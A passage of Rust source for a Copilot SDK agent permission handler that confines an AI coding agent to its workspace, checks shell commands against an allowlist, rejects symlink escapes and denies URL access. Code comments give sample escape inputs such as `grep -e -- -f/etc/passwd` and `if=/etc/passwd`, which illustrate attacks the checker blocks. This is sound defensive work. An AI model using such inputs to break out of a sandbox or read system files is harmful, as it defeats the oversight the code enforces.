//! Workspace-scoped Workflows Agent Mode over the GitHub Copilot SDK.
//!
//! Runs `copilot --server --stdio` in [`ClientMode::CodingAgent`] inside a
//! caller-provided workspace directory, enforcing Sokki's safety boundaries via
//! an explicit [`PermissionHandler`]:
//!
//! - File reads and writes are allowed only inside the canonical workspace
//!   directory (with lexical + ancestor canonicalization and symlink-escape
//!   rejection), unless overridden with `--allow-all-paths` / `--allow-all`.
//! - Shell commands are allowed only when they match the configured command
//!   prefixes (e.g. `sokki search`, `sokki get`, `chmod +x`), with zero shell
//!   chaining, command substitution, redirections, URLs, or workspace-escaping
//!   paths, unless overridden with `--allow-all`.
//! - URL fetches, MCP tools, hooks, memory, custom tools, extensions, and
//!   unknown permission kinds are denied by default.
//! - Requests flagged `managedApprovalRequired: true` always return
//!   [`PermissionResult::user_not_available`] so enterprise managed policy is
//!   never bypassed headlessly.

use std::collections::{HashMap, HashSet, VecDeque};
use std::ffi::OsString;
use std::path::{Component, Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};

use async_trait::async_trait;
use copilot_sdk::handler::{PermissionHandler, PermissionResult};
use copilot_sdk::session_events::AssistantMessageData;
use copilot_sdk::{
    Client, ClientMode, CreateSessionFilesystemOptions, CreateSessionOptions, MessageOptions,
    PermissionRequestData, PermissionRequestKind, RequestId, SessionId, SessionPermissionOptions,
    SystemMessageConfig, WorkingDirectoryTrust,
};
use serde::Deserialize;
use serde_json::Value;

use crate::error::{self, CopilotError, FailureKind};
use crate::transport;
use crate::{Answer, Request, STARTUP_TIMEOUT};

const MAX_TREE_SCAN_ENTRIES: usize = 16_384;
const MAX_TREE_SCAN_DEPTH: usize = 64;

/// Agent execution configuration for Workflows (`--agent copilot`).
pub struct AgentOptions<'a> {
    /// Working directory the agent may read and edit inside.
    pub dir: &'a Path,
    /// Allowed shell command prefixes (e.g. `&["sokki search", "sokki get"]`).
    pub commands: &'a [&'a str],
    /// Optional directory prepended to `PATH` (e.g. folder containing `sokki`).
    pub path_first: Option<&'a Path>,
    /// Optional user-edited policy flag tokens (`None` or empty = Sokki's
    /// default workspace + command policy).
    pub flags: Option<&'a [String]>,
}

/// Sokki's default visible policy flags for Copilot Workflows.
///
/// Shown in Settings › Workflows under the agent gear and parsed by
/// [`AgentPolicy::from_flags`] so the displayed safety rules match runtime
/// enforcement one-to-one.
pub fn default_agent_flags(commands: &[&str]) -> String {
    let mut parts = vec![
        "--allow-tools".to_string(),
        "Read,Edit,Write,Bash".to_string(),
        "--workspace-only".to_string(),
        "--deny-urls".to_string(),
    ];
    let cmds: Vec<&str> = commands
        .iter()
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .collect();
    if !cmds.is_empty() {
        parts.push("--allow-commands".to_string());
        parts.push(format!("\"{}\"", cmds.join(",")));
    }
    parts.join(" ")
}

/// Parsed permission policy enforced by [`AgentPermissionHandler`].
#[derive(Debug, Clone)]
pub struct AgentPolicy {
    pub workspace_dir: PathBuf,
    pub path_first: Option<PathBuf>,
    pub allow_read: bool,
    pub allow_write: bool,
    pub allow_shell: bool,
    pub workspace_only: bool,
    pub deny_urls: bool,
    pub allow_all: bool,
    pub allowed_commands: Vec<Vec<String>>,
}

impl AgentPolicy {
    /// Parse `flags` (or fall back to Sokki's defaults when empty) into an
    /// enforceable [`AgentPolicy`] anchored at `workspace_dir`.
    pub fn from_flags(
        workspace_dir: &Path,
        default_commands: &[&str],
        path_first: Option<&Path>,
        flags: Option<&str>,
    ) -> Result<Self, CopilotError> {
        let Some(raw) = flags.map(str::trim).filter(|s| !s.is_empty()) else {
            return Self::from_tokens(workspace_dir, default_commands, path_first, None);
        };
        let tokens = split_flags(raw)?;
        Self::from_tokens(workspace_dir, default_commands, path_first, Some(&tokens))
    }

    /// Parse pre-split flag tokens (as produced by `meeting_core::cli_llm::split_flags`)
    /// into an enforceable [`AgentPolicy`] anchored at `workspace_dir`.
    pub fn from_tokens(
        workspace_dir: &Path,
        default_commands: &[&str],
        path_first: Option<&Path>,
        tokens: Option<&[String]>,
    ) -> Result<Self, CopilotError> {
        let canonical_ws = std::fs::canonicalize(workspace_dir).map_err(|e| {
            CopilotError::new(
                FailureKind::Failed,
                format!(
                    "failed to canonicalize Copilot agent workspace {}: {e}",
                    workspace_dir.display()
                ),
            )
        })?;
        let canonical_path_first = path_first.and_then(|p| std::fs::canonicalize(p).ok());

        let mut policy = Self {
            workspace_dir: canonical_ws,
            path_first: canonical_path_first,
            allow_read: true,
            allow_write: true,
            allow_shell: true,
            workspace_only: true,
            deny_urls: true,
            allow_all: false,
            allowed_commands: default_commands
                .iter()
                .filter_map(|c| parse_command_prefix(c))
                .collect(),
        };

        let Some(tokens) = tokens.filter(|t| !t.is_empty()) else {
            return Ok(policy);
        };

        let mut i = 0;
        let mut replaced_commands = false;
        while i < tokens.len() {
            match tokens[i].as_str() {
                "--allow-tools" => {
                    i += 1;
                    let val = tokens.get(i).ok_or_else(|| {
                        CopilotError::new(FailureKind::Failed, "--allow-tools requires a value")
                    })?;
                    policy.allow_read = false;
                    policy.allow_write = false;
                    policy.allow_shell = false;
                    for item in val.split(',').map(str::trim).filter(|s| !s.is_empty()) {
                        match item.to_ascii_lowercase().as_str() {
                            "read" => policy.allow_read = true,
                            "edit" | "write" => policy.allow_write = true,
                            "bash" | "shell" => policy.allow_shell = true,
                            other => {
                                return Err(CopilotError::new(
                                    FailureKind::Failed,
                                    format!("unknown Copilot agent tool in --allow-tools: {other}"),
                                ));
                            }
                        }
                    }
                }
                "--workspace-only" => {
                    policy.workspace_only = true;
                }
                "--allow-all-paths" => {
                    policy.workspace_only = false;
                }
                "--deny-urls" => {
                    policy.deny_urls = true;
                }
                "--allow-urls" => {
                    policy.deny_urls = false;
                }
                "--allow-commands" => {
                    i += 1;
                    let val = tokens.get(i).ok_or_else(|| {
                        CopilotError::new(FailureKind::Failed, "--allow-commands requires a value")
                    })?;
                    policy.allowed_commands =
                        val.split(',').filter_map(parse_command_prefix).collect();
                    replaced_commands = true;
                }
                "--allow-cmd" => {
                    i += 1;
                    let val = tokens.get(i).ok_or_else(|| {
                        CopilotError::new(FailureKind::Failed, "--allow-cmd requires a value")
                    })?;
                    if !replaced_commands {
                        // Keep default commands and append the extra prefix.
                    }
                    if let Some(prefix) = parse_command_prefix(val) {
                        policy.allowed_commands.push(prefix);
                    }
                }
                "--allow-all" => {
                    policy.allow_all = true;
                    policy.allow_read = true;
                    policy.allow_write = true;
                    policy.allow_shell = true;
                    policy.workspace_only = false;
                    policy.deny_urls = false;
                }
                other => {
                    return Err(CopilotError::new(
                        FailureKind::Failed,
                        format!("unknown Copilot agent flag: {other}"),
                    ));
                }
            }
            i += 1;
        }

        Ok(policy)
    }

    /// Evaluate a single SDK [`PermissionRequestData`] against this policy.
    pub fn evaluate(&self, data: &PermissionRequestData) -> PermissionResult {
        if data.managed_approval_required == Some(true) {
            return PermissionResult::user_not_available();
        }
        let payload = Value::from(data);
        if payload
            .get("managedApprovalRequired")
            .and_then(Value::as_bool)
            == Some(true)
        {
            return PermissionResult::user_not_available();
        }

        let kind = data.kind.or_else(|| {
            payload
                .get("kind")
                .and_then(Value::as_str)
                .and_then(parse_kind_str)
        });

        match kind {
            Some(PermissionRequestKind::Read) => self.eval_read(&payload),
            Some(PermissionRequestKind::Write) => self.eval_write(&payload),
            Some(PermissionRequestKind::Shell) => self.eval_shell(&payload),
            Some(PermissionRequestKind::Url) => self.eval_url(),
            Some(PermissionRequestKind::ExtensionLaunch | PermissionRequestKind::Unknown)
            | None => PermissionResult::reject(Some(
                "permission kind denied by Sokki workflow policy".into(),
            )),
            Some(
                PermissionRequestKind::Mcp
                | PermissionRequestKind::CustomTool
                | PermissionRequestKind::Memory
                | PermissionRequestKind::Hook,
            ) => {
                if self.allow_all {
                    PermissionResult::approve_once()
                } else {
                    PermissionResult::reject(Some(
                        "non-workspace tool denied by Sokki workflow policy".into(),
                    ))
                }
            }
            _ => PermissionResult::reject(Some(
                "unrecognized permission kind denied by Sokki workflow policy".into(),
            )),
        }
    }

    fn eval_read(&self, payload: &Value) -> PermissionResult {
        if !self.allow_read {
            return PermissionResult::reject(Some("read tool is disabled by policy".into()));
        }
        if self.allow_all {
            return PermissionResult::approve_once();
        }
        if is_sandbox_bypass(payload) {
            return PermissionResult::reject(Some(
                "sandbox bypass denied by Sokki workflow policy".into(),
            ));
        }
        if !self.workspace_only {
            return PermissionResult::approve_once();
        }
        let Some(raw_path) = payload
            .get("resolvedPath")
            .or_else(|| payload.get("path"))
            .and_then(Value::as_str)
            .filter(|s| !s.trim().is_empty())
        else {
            return PermissionResult::reject(Some(
                "read request missing target path; denied by Sokki workflow policy".into(),
            ));
        };
        let Some(resolved) = resolve_path_strict(&self.workspace_dir, Path::new(raw_path)) else {
            return PermissionResult::reject(Some(
                "read outside the meeting workspace is denied by Sokki workflow policy".into(),
            ));
        };
        if !resolved.starts_with(&self.workspace_dir) {
            return PermissionResult::reject(Some(
                "read outside the meeting workspace is denied by Sokki workflow policy".into(),
            ));
        }
        if resolved.is_dir() && !self.directory_tree_contained_in_workspace(&resolved) {
            return PermissionResult::reject(Some(
                "directory safety could not be verified within the meeting workspace; denied by Sokki workflow policy"
                    .into(),
            ));
        }
        PermissionResult::approve_once()
    }

    fn eval_write(&self, payload: &Value) -> PermissionResult {
        if !self.allow_write {
            return PermissionResult::reject(Some("write tool is disabled by policy".into()));
        }
        if self.allow_all {
            return PermissionResult::approve_once();
        }
        if is_sandbox_bypass(payload) {
            return PermissionResult::reject(Some(
                "sandbox bypass denied by Sokki workflow policy".into(),
            ));
        }
        if !self.workspace_only {
            return PermissionResult::approve_once();
        }

        let mut paths = Vec::new();
        for key in ["resolvedPath", "fileName", "path"] {
            if let Some(p) = payload
                .get(key)
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
            {
                paths.push(p);
            }
        }
        if let Some(edits) = payload.get("fileEdits").and_then(Value::as_array) {
            for edit in edits {
                for side in ["before", "after"] {
                    if let Some(p) = edit
                        .get(side)
                        .and_then(|v| v.get("path"))
                        .and_then(Value::as_str)
                        .filter(|s| !s.trim().is_empty())
                    {
                        paths.push(p);
                    }
                }
            }
        }
        if paths.is_empty() {
            return PermissionResult::reject(Some(
                "write request missing target path; denied by Sokki workflow policy".into(),
            ));
        }
        if paths.into_iter().all(|p| self.path_inside_workspace(p)) {
            PermissionResult::approve_once()
        } else {
            PermissionResult::reject(Some(
                "write outside the meeting workspace is denied by Sokki workflow policy".into(),
            ))
        }
    }

    fn eval_shell(&self, payload: &Value) -> PermissionResult {
        if !self.allow_shell {
            return PermissionResult::reject(Some("shell tool is disabled by policy".into()));
        }
        if self.allow_all {
            return PermissionResult::approve_once();
        }
        if is_sandbox_bypass(payload) {
            return PermissionResult::reject(Some(
                "sandbox bypass denied by Sokki workflow policy".into(),
            ));
        }
        if self.deny_urls {
            if let Some(urls) = payload.get("possibleUrls").and_then(Value::as_array) {
                if !urls.is_empty() {
                    return PermissionResult::reject(Some(
                        "network/URL access in shell commands is denied by Sokki workflow policy"
                            .into(),
                    ));
                }
            }
        }
        if payload
            .get("hasWriteFileRedirection")
            .and_then(Value::as_bool)
            == Some(true)
        {
            return PermissionResult::reject(Some(
                "shell file redirection is denied; use file write tools inside the workspace"
                    .into(),
            ));
        }
        let effective_cwd = if self.workspace_only {
            let resolved_cwd = if let Some(cwd) = payload
                .get("resolvedWorkingDirectory")
                .or_else(|| payload.get("workingDirectory"))
                .or_else(|| payload.get("cwd"))
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
            {
                let Some(resolved) = resolve_path_strict(&self.workspace_dir, Path::new(cwd))
                else {
                    return PermissionResult::reject(Some(
                        "shell working directory outside workspace denied by Sokki workflow policy"
                            .into(),
                    ));
                };
                if !resolved.starts_with(&self.workspace_dir) {
                    return PermissionResult::reject(Some(
                        "shell working directory outside workspace denied by Sokki workflow policy"
                            .into(),
                    ));
                }
                resolved
            } else {
                self.workspace_dir.clone()
            };
            if let Some(paths) = payload.get("possiblePaths").and_then(Value::as_array) {
                for p in paths.iter().filter_map(Value::as_str) {
                    if !p.trim().is_empty() && !self.shell_path_allowed(&resolved_cwd, p) {
                        return PermissionResult::reject(Some(
                            "shell path outside workspace denied by Sokki workflow policy".into(),
                        ));
                    }
                }
            }
            if let Some(resolved) = payload.get("resolvedPaths").and_then(Value::as_object) {
                for p in resolved.values().filter_map(Value::as_str) {
                    if !p.trim().is_empty() && !self.shell_path_allowed(&resolved_cwd, p) {
                        return PermissionResult::reject(Some(
                            "resolved shell path outside workspace denied by Sokki workflow policy"
                                .into(),
                        ));
                    }
                }
            }
            resolved_cwd
        } else {
            self.workspace_dir.clone()
        };

        let Some(cmd_text) = payload
            .get("fullCommandText")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        else {
            return PermissionResult::reject(Some(
                "shell request missing command text; denied by Sokki workflow policy".into(),
            ));
        };

        if !self.shell_command_allowed(&effective_cwd, cmd_text) {
            return PermissionResult::reject(Some(
                "shell command is not in Sokki's allowlist for this workflow".into(),
            ));
        }

        // Defense in depth: if the runtime also parsed command identifiers,
        // verify every command identifier matches an allowed prefix too.
        if let Some(cmds) = payload.get("commands").and_then(Value::as_array) {
            for entry in cmds {
                if let Some(ident) = entry.get("identifier").and_then(Value::as_str) {
                    if !self.command_identifier_allowed(ident) {
                        return PermissionResult::reject(Some(
                            "subcommand is not in Sokki's allowlist for this workflow".into(),
                        ));
                    }
                }
            }
        }

        PermissionResult::approve_once()
    }

    fn eval_url(&self) -> PermissionResult {
        if self.allow_all || !self.deny_urls {
            PermissionResult::approve_once()
        } else {
            PermissionResult::reject(Some("URL access is denied by Sokki workflow policy".into()))
        }
    }

    fn path_inside_workspace(&self, raw: &str) -> bool {
        let Some(resolved) = resolve_path_strict(&self.workspace_dir, Path::new(raw)) else {
            return false;
        };
        resolved.starts_with(&self.workspace_dir)
    }

    /// Recursively verify that every entry reachable inside `root_dir`
    /// (including transitive targets of in-workspace directory symlinks) stays
    /// within `self.workspace_dir`, with no dangling, cyclic, or external
    /// symlinks. Fails closed on I/O errors or safety bounds.
    fn directory_tree_contained_in_workspace(&self, root_dir: &Path) -> bool {
        let Ok(canon_root) = std::fs::canonicalize(root_dir) else {
            return false;
        };
        if !canon_root.starts_with(&self.workspace_dir) {
            return false;
        }
        let mut seen_entries = 0usize;
        let mut active: HashSet<PathBuf> = HashSet::new();
        let mut completed: HashMap<PathBuf, usize> = HashMap::new();
        self.walk_contained_dir(
            &canon_root,
            0,
            MAX_TREE_SCAN_ENTRIES,
            MAX_TREE_SCAN_DEPTH,
            &mut seen_entries,
            &mut active,
            &mut completed,
        )
        .is_some()
    }

    #[allow(clippy::too_many_arguments)]
    fn walk_contained_dir(
        &self,
        dir: &Path,
        depth: usize,
        max_entries: usize,
        max_depth: usize,
        seen_entries: &mut usize,
        active: &mut HashSet<PathBuf>,
        completed: &mut HashMap<PathBuf, usize>,
    ) -> Option<usize> {
        if depth > max_depth {
            return None;
        }
        if let Some(&subtree_height) = completed.get(dir) {
            return (depth + subtree_height <= max_depth).then_some(subtree_height);
        }
        if !active.insert(dir.to_path_buf()) {
            // Symlink cycle back to an active ancestor directory — fail closed.
            return None;
        }
        let entries = std::fs::read_dir(dir).ok()?;
        let mut max_child_height = 0usize;
        for entry_res in entries {
            *seen_entries += 1;
            if *seen_entries > max_entries {
                active.remove(dir);
                return None;
            }
            let entry = entry_res.ok()?;
            let ft = entry.file_type().ok()?;
            let path = entry.path();
            if ft.is_symlink() {
                let resolved = resolve_path_strict(dir, &path)?;
                if !resolved.starts_with(&self.workspace_dir) {
                    active.remove(dir);
                    return None;
                }
                let target_meta = std::fs::metadata(&resolved).ok()?;
                if target_meta.is_dir() {
                    let child_h = self.walk_contained_dir(
                        &resolved,
                        depth + 1,
                        max_entries,
                        max_depth,
                        seen_entries,
                        active,
                        completed,
                    )?;
                    max_child_height = max_child_height.max(child_h + 1);
                }
            } else if ft.is_dir() {
                let canon_child = std::fs::canonicalize(&path).ok()?;
                if !canon_child.starts_with(&self.workspace_dir) {
                    active.remove(dir);
                    return None;
                }
                let child_h = self.walk_contained_dir(
                    &canon_child,
                    depth + 1,
                    max_entries,
                    max_depth,
                    seen_entries,
                    active,
                    completed,
                )?;
                max_child_height = max_child_height.max(child_h + 1);
            }
        }
        active.remove(dir);
        completed.insert(dir.to_path_buf(), max_child_height);
        Some(max_child_height)
    }

    fn shell_path_allowed(&self, base_dir: &Path, raw: &str) -> bool {
        let p = Path::new(raw);
        if let Some(resolved) = resolve_path_strict(base_dir, p) {
            if resolved.starts_with(&self.workspace_dir) {
                return !resolved.is_dir() || self.directory_tree_contained_in_workspace(&resolved);
            }
        }
        // Allow referencing an allowed command binary inside `path_first`
        // (e.g. `/Applications/Sokki.app/.../sokki`).
        if let Some(dir) = &self.path_first {
            if p.is_absolute() {
                if let Some(canon) = resolve_path_strict(base_dir, p) {
                    if canon.parent() == Some(dir.as_path()) {
                        if let Some(name) = canon.file_name().and_then(|n| n.to_str()) {
                            return self.allowed_commands.iter().any(|prefix| {
                                prefix.first().is_some_and(|bin| bin_matches(name, bin))
                            });
                        }
                    }
                }
            }
        }
        false
    }

    fn shell_arg_allowed_in_workspace(&self, base_dir: &Path, arg: &str) -> bool {
        let has_path_marker = |s: &str| -> bool {
            s.contains('/')
                || s.contains('\\')
                || s.contains("..")
                || s.contains('~')
                || (s.len() >= 2
                    && s.as_bytes()
                        .windows(2)
                        .any(|w| w[0].is_ascii_alphabetic() && w[1] == b':'))
        };
        let check_candidate = |cand: &str| -> bool {
            if cand.starts_with('~') {
                return false;
            }
            let has_win_drive = cand.len() >= 2
                && cand.as_bytes()[0].is_ascii_alphabetic()
                && cand.as_bytes()[1] == b':';
            #[cfg(not(windows))]
            if has_win_drive || cand.starts_with('\\') {
                return false;
            }
            let looks_like_path = cand.starts_with('/')
                || cand.starts_with('\\')
                || cand == "."
                || cand == ".."
                || cand.starts_with("../")
                || cand.starts_with("..\\")
                || cand.starts_with("./")
                || cand.starts_with(".\\")
                || cand.contains('/')
                || cand.contains('\\')
                || has_win_drive;
            let meta = std::fs::symlink_metadata(base_dir.join(cand)).ok();
            let is_symlink = meta.as_ref().is_some_and(|m| m.file_type().is_symlink());
            let is_dir = meta.as_ref().is_some_and(|m| m.file_type().is_dir());
            if looks_like_path || is_symlink || is_dir {
                let Some(resolved) = resolve_path_strict(base_dir, Path::new(cand)) else {
                    return false;
                };
                if !resolved.starts_with(&self.workspace_dir) {
                    return false;
                }
                if resolved.is_dir() && !self.directory_tree_contained_in_workspace(&resolved) {
                    return false;
                }
                true
            } else {
                true
            }
        };

        // 1. Option tokens without `=`:
        //    Always validate BOTH option syntax and the full literal token so
        //    commands that consume `--` as an option value (e.g. `grep -e --
        //    -f/etc/passwd`) cannot create a parser differential, while literal
        //    option-named symlinks (e.g. `-f`, `--`) are still checked on disk.
        if arg.starts_with('-') && !arg.contains('=') {
            let rest = arg.trim_start_matches('-');
            if has_path_marker(rest) {
                return false;
            }
            if !arg.starts_with("--") && arg.len() > 2 {
                let mut iter = arg[1..].char_indices();
                let _ = iter.next(); // skip first short-option char
                for (offset, _) in iter {
                    let suffix = &arg[1 + offset..];
                    if !check_candidate(suffix) {
                        return false;
                    }
                }
            }
            return check_candidate(arg);
        }

        // 2. Assignment tokens (`--flag=value`, `-f=value`, and bare
        //    `key=value` operands like `if=/etc/passwd` or `of=escape_link`):
        //    validate non-flag keys, any attached short-option suffixes, full
        //    path if the first component exists on disk in `base_dir` (e.g. a
        //    literal symlink named `-a=foo`), and every value suffix after `=`
        //    (including nested `=`).
        if let Some((lhs, rhs)) = arg.split_once('=') {
            if let Some(stripped_lhs) = lhs.strip_prefix('-') {
                if has_path_marker(stripped_lhs.trim_start_matches('-')) {
                    return false;
                }
                if !lhs.starts_with("--") && lhs.len() > 2 {
                    let mut iter = stripped_lhs.char_indices();
                    let _ = iter.next();
                    for (offset, _) in iter {
                        let lhs_suffix = &lhs[1 + offset..];
                        let full_suffix = &arg[1 + offset..];
                        if !check_candidate(lhs_suffix) || !check_candidate(full_suffix) {
                            return false;
                        }
                    }
                }
            } else if !lhs.is_empty() && !check_candidate(lhs) {
                return false;
            }
            let first_comp_exists = Path::new(arg)
                .components()
                .next()
                .is_some_and(|c| std::fs::symlink_metadata(base_dir.join(c.as_os_str())).is_ok());
            if first_comp_exists && !check_candidate(arg) {
                return false;
            }
            let mut rem = rhs;
            loop {
                if !rem.is_empty() && !check_candidate(rem) {
                    return false;
                }
                match rem.split_once('=') {
                    Some((_, next)) => rem = next,
                    None => break,
                }
            }
            return true;
        }

        // 3. Plain positional arguments.
        check_candidate(arg)
    }

    fn shell_command_allowed(&self, base_dir: &Path, cmd_text: &str) -> bool {
        if self.allowed_commands.is_empty() {
            return false;
        }
        if has_forbidden_shell_syntax(cmd_text) {
            return false;
        }
        let Ok(argv) = split_flags(cmd_text) else {
            return false;
        };
        if argv.is_empty() {
            return false;
        }
        if !self.argv_matches_allowlist(&argv) {
            return false;
        }
        if self.workspace_only {
            // Validate every argument under BOTH option/assignment rules and
            // literal-path rules without switching parser modes on `--`, since
            // an earlier option (e.g. `-e --`) may consume `--` as its value.
            let mut has_traversal_flag = false;
            for arg in &argv[1..] {
                if is_traversal_or_follow_flag(arg) {
                    has_traversal_flag = true;
                }
                if !self.shell_arg_allowed_in_workspace(base_dir, arg) {
                    return false;
                }
            }
            // Any non-`sokki` command (e.g. `ls`, `chmod`, `find`, `grep`, `rg`)
            // or any command carrying recursive/symlink-following flags can
            // implicitly traverse `base_dir` without naming a directory operand.
            // Reject when `base_dir` contains any nested symlink escaping the
            // workspace.
            let is_sokki_bin = self.program_matches(&argv[0], "sokki");
            if (!is_sokki_bin || has_traversal_flag)
                && !self.directory_tree_contained_in_workspace(base_dir)
            {
                return false;
            }
        }
        true
    }

    fn command_identifier_allowed(&self, ident: &str) -> bool {
        let Ok(argv) = split_flags(ident.trim()) else {
            return false;
        };
        let Some(first) = argv.first() else {
            return false;
        };
        self.allowed_commands.iter().any(|prefix| {
            let Some(bin) = prefix.first() else {
                return false;
            };
            if !self.program_matches(first, bin) {
                return false;
            }
            // Runtime identifiers may be just the program name (e.g. "sokki")
            // or program + subcommand (e.g. "sokki search").
            if argv.len() == 1 {
                true
            } else {
                argv.len() >= prefix.len() && argv[1..prefix.len()] == prefix[1..]
            }
        })
    }

    fn argv_matches_allowlist(&self, argv: &[String]) -> bool {
        self.allowed_commands.iter().any(|prefix| {
            if prefix.is_empty() || argv.len() < prefix.len() {
                return false;
            }
            self.program_matches(&argv[0], &prefix[0]) && argv[1..prefix.len()] == prefix[1..]
        })
    }

    fn program_matches(&self, invoked: &str, allowed_bin: &str) -> bool {
        if bin_matches(invoked, allowed_bin) {
            return true;
        }
        // Allow explicit path to the binary inside `path_first` (e.g.
        // `/Applications/Sokki.app/.../sokki`).
        if let Some(dir) = &self.path_first {
            let p = Path::new(invoked);
            if p.is_absolute() {
                if let Some(canon) = resolve_path_strict(&self.workspace_dir, p) {
                    if canon.parent() == Some(dir.as_path()) {
                        if let Some(name) = canon.file_name().and_then(|n| n.to_str()) {
                            return bin_matches(name, allowed_bin);
                        }
                    }
                }
            }
        }
        false
    }
}

struct AgentPermissionHandler {
    policy: Arc<AgentPolicy>,
    #[cfg(test)]
    before_evaluate: Option<Arc<dyn Fn() + Send + Sync>>,
}

impl AgentPermissionHandler {
    fn new(policy: Arc<AgentPolicy>) -> Self {
        Self {
            policy,
            #[cfg(test)]
            before_evaluate: None,
        }
    }
}

#[async_trait]
impl PermissionHandler for AgentPermissionHandler {
    async fn handle(
        &self,
        _session_id: SessionId,
        _request_id: RequestId,
        data: PermissionRequestData,
    ) -> PermissionResult {
        let policy = Arc::clone(&self.policy);
        #[cfg(test)]
        let before_evaluate = self.before_evaluate.clone();
        match tokio::task::spawn_blocking(move || {
            #[cfg(test)]
            if let Some(hook) = before_evaluate {
                hook();
            }
            policy.evaluate(&data)
        })
        .await
        {
            Ok(result) => result,
            Err(_) => PermissionResult::reject(Some(
                "permission evaluation failed; denied by Sokki workflow policy".into(),
            )),
        }
    }
}

/// Run a workspace-scoped Copilot SDK agent session (for Workflows).
pub(crate) async fn run_agent_async(
    req: &Request<'_>,
    agent: &AgentOptions<'_>,
) -> Result<Answer, CopilotError> {
    let started = Instant::now();
    let policy =
        AgentPolicy::from_tokens(agent.dir, agent.commands, agent.path_first, agent.flags)?;
    let env_path = build_agent_path(agent.path_first, req.env_path);

    let (client, guard, work_dir, config_dir) = transport::spawn_client_with_options(
        req.binary,
        req.background,
        STARTUP_TIMEOUT,
        env_path.as_deref(),
        ClientMode::CodingAgent,
        Some(agent.dir),
    )
    .await?;

    let result = run_agent_on_client(&client, req, &policy, &work_dir, &config_dir, started).await;
    let stderr = guard.stderr_summary();
    guard.shutdown(client).await;

    result.map_err(|e| {
        if e.failure == FailureKind::Failed && !stderr.is_empty() {
            error::classify_error(&e.detail, &stderr)
        } else {
            e
        }
    })
}

async fn run_agent_on_client(
    client: &Client,
    req: &Request<'_>,
    policy: &AgentPolicy,
    work_dir: &Path,
    config_dir: &Path,
    started: Instant,
) -> Result<Answer, CopilotError> {
    let mut opts = CreateSessionOptions::default();
    opts.working_directory = Some(work_dir.to_path_buf());
    opts.config_directory = Some(config_dir.to_path_buf());
    opts.enable_config_discovery = Some(false);
    opts.mcp.servers = Some(Default::default());
    opts.filesystem = CreateSessionFilesystemOptions::new()
        .with_trust_working_directory(WorkingDirectoryTrust::Session);
    opts.permissions = SessionPermissionOptions::new().with_on_request(Arc::new(
        AgentPermissionHandler::new(Arc::new(policy.clone())),
    ));

    if policy.deny_urls && !policy.allow_all {
        opts.tools = opts
            .tools
            .with_excluded_tools(["web_fetch", "fetch_url", "web_search"]);
    }

    let requested_model = req.model.trim();
    if !requested_model.is_empty() && !requested_model.eq_ignore_ascii_case("auto") {
        opts.model = Some(requested_model.to_string());
    }

    if !req.system.is_empty() {
        opts.system_message = Some(
            SystemMessageConfig::new()
                .with_mode("append")
                .with_content(req.system),
        );
    }

    let session = tokio::time::timeout(STARTUP_TIMEOUT, client.create_session(opts))
        .await
        .map_err(|_| CopilotError::new(FailureKind::Timeout, "session creation timed out"))?
        .map_err(|e| error::classify_error(&e.to_string(), ""))?;

    let mut msg = MessageOptions::new(req.prompt);
    msg.wait_timeout = Some(req.timeout);
    if let Some(schema) = req.schema {
        msg = msg.with_response_schema(schema.clone());
    }

    let send_res = tokio::time::timeout(
        req.timeout + Duration::from_secs(2),
        session.send_and_wait(msg),
    )
    .await;
    let _ = tokio::time::timeout(Duration::from_secs(2), session.disconnect()).await;

    let event = match send_res {
        Ok(Ok(Some(ev))) => ev,
        Ok(Ok(None)) => {
            return Err(CopilotError::new(
                FailureKind::Failed,
                "Copilot agent session ended without an assistant response",
            ));
        }
        Ok(Err(e)) => return Err(error::classify_error(&e.to_string(), "")),
        Err(_) => {
            return Err(CopilotError::new(
                FailureKind::Timeout,
                "Copilot agent request timed out",
            ));
        }
    };

    let data = AssistantMessageData::deserialize(&event.data).map_err(|e| {
        CopilotError::new(
            FailureKind::Failed,
            format!("failed to decode assistant message: {e}"),
        )
    })?;

    let text = if req.schema.is_some() {
        error::extract_json_payload(&data.content)?
    } else {
        let trimmed = data.content.trim().to_string();
        if trimmed.is_empty() {
            return Err(CopilotError::new(
                FailureKind::Failed,
                "Copilot agent returned an empty response",
            ));
        }
        trimmed
    };

    let model = data
        .model
        .filter(|m| !m.trim().is_empty())
        .unwrap_or_else(|| {
            if requested_model.is_empty() {
                "auto".to_string()
            } else {
                requested_model.to_string()
            }
        });

    Ok(Answer {
        text,
        model,
        elapsed: started.elapsed(),
    })
}

fn build_agent_path(path_first: Option<&Path>, env_path: Option<&str>) -> Option<String> {
    let mut dirs: Vec<PathBuf> = Vec::new();
    if let Some(first) = path_first {
        dirs.push(first.to_path_buf());
    }
    if let Some(base) = env_path.filter(|p| !p.trim().is_empty()) {
        dirs.extend(std::env::split_paths(base));
    } else if let Some(inherited) = std::env::var_os("PATH") {
        dirs.extend(std::env::split_paths(&inherited));
    }
    if dirs.is_empty() {
        return None;
    }
    std::env::join_paths(dirs)
        .ok()
        .and_then(|s: OsString| s.into_string().ok())
}

fn is_sandbox_bypass(payload: &Value) -> bool {
    payload.get("requestSandboxBypass").and_then(Value::as_bool) == Some(true)
}

fn parse_kind_str(s: &str) -> Option<PermissionRequestKind> {
    match s {
        "shell" => Some(PermissionRequestKind::Shell),
        "write" => Some(PermissionRequestKind::Write),
        "read" => Some(PermissionRequestKind::Read),
        "url" => Some(PermissionRequestKind::Url),
        "mcp" => Some(PermissionRequestKind::Mcp),
        "custom-tool" => Some(PermissionRequestKind::CustomTool),
        "memory" => Some(PermissionRequestKind::Memory),
        "hook" => Some(PermissionRequestKind::Hook),
        "extension-launch" => Some(PermissionRequestKind::ExtensionLaunch),
        _ => Some(PermissionRequestKind::Unknown),
    }
}

fn parse_command_prefix(s: &str) -> Option<Vec<String>> {
    let parts: Vec<String> = s.split_whitespace().map(str::to_string).collect();
    if parts.is_empty() {
        None
    } else {
        Some(parts)
    }
}

fn bin_matches(invoked: &str, allowed: &str) -> bool {
    #[cfg(windows)]
    {
        let a = invoked.strip_suffix(".exe").unwrap_or(invoked);
        let b = allowed.strip_suffix(".exe").unwrap_or(allowed);
        a.eq_ignore_ascii_case(b)
    }
    #[cfg(not(windows))]
    {
        invoked == allowed
    }
}

/// Shell-like quote splitting matching `meeting_core::cli_llm::split_flags`.
pub fn split_flags(line: &str) -> Result<Vec<String>, CopilotError> {
    let mut out = Vec::new();
    let mut cur = String::new();
